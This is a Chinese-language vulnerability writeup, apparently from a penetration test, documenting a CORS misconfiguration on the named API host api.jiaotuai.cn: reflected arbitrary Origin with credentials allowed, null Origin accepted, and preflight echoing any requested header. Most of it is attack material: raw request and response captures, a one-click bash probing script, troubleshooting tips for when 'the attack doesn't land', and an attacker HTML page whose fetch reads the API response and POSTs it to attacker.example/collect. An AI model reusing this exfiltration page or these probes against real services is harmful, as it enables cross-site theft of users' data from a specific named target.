# CORS 配置缺陷：反射任意 Origin + 允许凭据 + 预检放行任意头

## 1. 前置条件
- 目标 API 可从执行机直连（本例 https://api.jiaotuai.cn，HTTP/2，server: nginx）。
- 本机若配置了 HTTP 代理，一律加 `--noproxy '*'`，否则回显可能不是目标的。
- 需要至少一个返回 200 的只读业务接口（本例 `/api/v1/productSet/init`，登录前即可访问，响应体 `{"code":200,"msg":"操作成功","data":{...}}`）。
- 需要一个「已登录用户浏览器会携带的凭据形态」：本例当前鉴权走 `Authorization` 头、响应不下发 `Set-Cookie`，所以完整利用取决于令牌泄露面；一旦该站改为 Cookie 会话，即升级为完整的跨站带凭据读取。

## 2. 指纹 / 入口发现
- 从前端 bundle 或浏览器 DevTools 抓 `api.jiaotuai.cn` 的 `/api/v1/*` 请求；`/api/v1/productSet/init`、`/api/v1/user/login` 均为实测存在。
- 响应头形态：`server: nginx`、`content-type: application/json`、`vary: Origin`、`x-cache: MISS`。`vary: Origin` 本身就说明后端会按 Origin 动态生成 CORS 头，是重点观察项。

## 3. 复现请求（实测原文）

### 3.1 任意 Origin 反射 + 允许凭据
```http
GET /api/v1/productSet/init HTTP/1.1
Host: api.jiaotuai.cn
Origin: https://evil.example
Accept: */*
```
```http
HTTP/2 200
server: nginx
content-type: application/json
access-control-allow-origin: https://evil.example
vary: Origin
vary: Access-Control-Request-Method
vary: Access-Control-Request-Headers
access-control-allow-credentials: true
x-cache: MISS

{"code":200,"msg":"操作成功","data":{"designers":[{"code":"...","name":"...","icon":"https://<静态COS域名>/designer/...","description":"...","mode":"gemini","enabled":true, ...}]}}
```
`Access-Control-Allow-Origin` 不是固定白名单，而是把你发的 Origin 原样回显；同时 `Access-Control-Allow-Credentials: true`，浏览器会允许跨域页面读取该响应体（前提是攻击页 `credentials: 'include'` 且目标确实下发可被浏览器自动携带的凭据）。

### 3.2 null Origin 同样放行
```http
GET /api/v1/productSet/init HTTP/1.1
Host: api.jiaotuai.cn
Origin: null
```
```http
HTTP/2 200
access-control-allow-origin: null
vary: Origin
access-control-allow-credentials: true
```
`Origin: null` 放行意味着 `data:` / `file:` / sandbox iframe 等无源上下文也能发起并读取，扩大可利用面（这类上下文更容易被诱导打开）。

### 3.3 预检放行任意自定义请求头
```http
OPTIONS /api/v1/user/login HTTP/1.1
Host: api.jiaotuai.cn
Origin: https://evil.example
Access-Control-Request-Method: POST
Access-Control-Request-Headers: authorization,content-type,x-evil
```
```http
HTTP/2 200
content-length: 0
access-control-allow-headers: authorization, content-type, x-evil
access-control-allow-origin: https://evil.example
vary: Origin
vary: Access-Control-Request-Method
vary: Access-Control-Request-Headers
access-control-allow-credentials: true
access-control-allow-methods: POST
access-control-max-age: 1800
```
后端对请求头不做白名单校验，把你申请的头原样回显，连自造的 `x-evil` 都放行。攻击页可直接发带 `Authorization`/自定义头的跨域 POST，并 `max-age 1800` 内免二次预检。

### 3.4 阴性对照（必须做）
不带 Origin 的同一 GET：
```http
GET /api/v1/productSet/init HTTP/1.1
Host: api.jiaotuai.cn
Accept: */*
```
```http
HTTP/2 200
content-type: application/json
vary: Origin
vary: Access-Control-Request-Method
vary: Access-Control-Request-Headers
x-cache: MISS
```
**没有任何 `access-control-*` 头**。这说明 CORS 头是按 Origin 动态生成的：不带 Origin 就看不到，所以「照着打却打不通」的第一原因就是漏了 `Origin` 头。

## 4. 一键取证脚本
```bash
#!/usr/bin/env bash
# usage: bash cors_reflect_check.sh https://api.jiaotuai.cn /api/v1/productSet/init /api/v1/user/login
T="${1:?base}"; READ="${2:-/api/v1/productSet/init}"; LOGIN="${3:-/api/v1/user/login}"
C="curl -sk --noproxy '*' -m 20"
echo "### [1] evil Origin"
$C -D - -o /tmp/cors_body.json "$T$READ" -H 'Origin: https://evil.example' -H 'Accept: */*' | tr -d '\r' | grep -iE 'HTTP/|access-control|vary'
echo "### [2] null Origin"
$C -D - -o /dev/null "$T$READ" -H 'Origin: null' | tr -d '\r' | grep -iE 'HTTP/|access-control'
echo "### [3] preflight"
$C -D - -o /dev/null -X OPTIONS "$T$LOGIN" -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: authorization,content-type,x-evil' | tr -d '\r' | grep -iE 'HTTP/|access-control'
echo "### [4] control (no Origin)"
$C -D - -o /dev/null "$T$READ" | tr -d '\r' | grep -iE 'HTTP/|access-control'
echo "### body head"
head -c 200 /tmp/cors_body.json; echo
```
判定：1) ACAO 等于 `https://evil.example` 且 ACAC=true；2) ACAO: null 且 ACAC=true；3) ACAH 回显 `authorization` 与 `x-evil`；4) 对照无 ACAO。四条满足即成立。

## 5. 利用验证（浏览器侧，证明响应体可跨域读）
攻击者页面：
```html
<script>
fetch('https://api.jiaotuai.cn/api/v1/productSet/init', {
  method: 'GET',
  credentials: 'include',
  headers: {'Accept': '*/*'}
})
.then(r => r.text())
.then(t => fetch('https://attacker.example/collect', {method:'POST', mode:'no-cors', body:t}));
</script>
```
判定「真能读」：浏览器 DevTools Network 中该跨域请求状态为 200，且 Console 里 `r.text()` 能打出业务 JSON；若浏览器报 `CORS policy: ... credentials` 则说明 ACAO/ACAC 配对不成立，需回看响应头。当前站点鉴权用 `Authorization` 头而非 Cookie，所以恶意页无法自动带令牌 —— 这一点决定了当下是 medium；补上令牌泄露（前端硬编码 / URL 参数 / 日志 / 第三方脚本）或站点改 Cookie 会话后即为完整跨站凭证读取。

## 6. 常见失败原因（照着打不通时逐条排查）
1. **漏发 Origin**：不带 Origin 时目标不返回任何 ACAO，看着像「没洞」。必须显式 `-H 'Origin: ...'`。
2. **本机代理**：未加 `--noproxy '*'`，回显来自代理或代理改写了头。
3. **请求了 404/301 的路径**：本例 CORS 头是在业务响应上出现；换路径先用不带 Origin 的对照确认是 200 且是 JSON。
4. **ACAO 是固定域名而非回显**：把 Origin 换成两个不同值（如 `https://a.example`、`https://b.example`）各打一次；若两次 ACAO 都等于同一个站内域名，则是白名单，不是反射，不成立。
5. **ACAC 缺失或 false**：没有 `access-control-allow-credentials: true` 时浏览器不会带 Cookie，也不让你读带凭据响应，降级为普通跨域读公开数据（通常不算洞）。
6. **预检未放行所需头**：若 ACAH 不含 `authorization`，说明只放行了简单头，带令牌的跨域 POST 会被浏览器拦下；此时回到 ACAO/ACAC 判断，别把「预检通过」当成整条链已成立。
7. **把 `Access-Control-Allow-Origin: *` 当成本洞**：`*` 与 `ACAC: true` 组合会被浏览器拒绝；本洞的关键是「回显任意 Origin + ACAC true」，与通配符不是一回事。

## 7. 影响与定级口径
- 成立：任意第三方站点（含 `null` 源）可对已登录用户浏览器发起跨域请求并读取响应体，预检放行任意自定义头。
- 放大条件：目标存在 Cookie 会话，或 `Authorization` 令牌可通过其他面（前端硬编码、URL 泄露、第三方脚本、日志）获得。
- 本例定级 medium：CORS 配置本身完整成立（任意 Origin + 凭据 + 任意头预检），但当前鉴权依赖 `Authorization` 头且不下发 `Set-Cookie`，缺一个自动携带凭据的环节；补上即 high。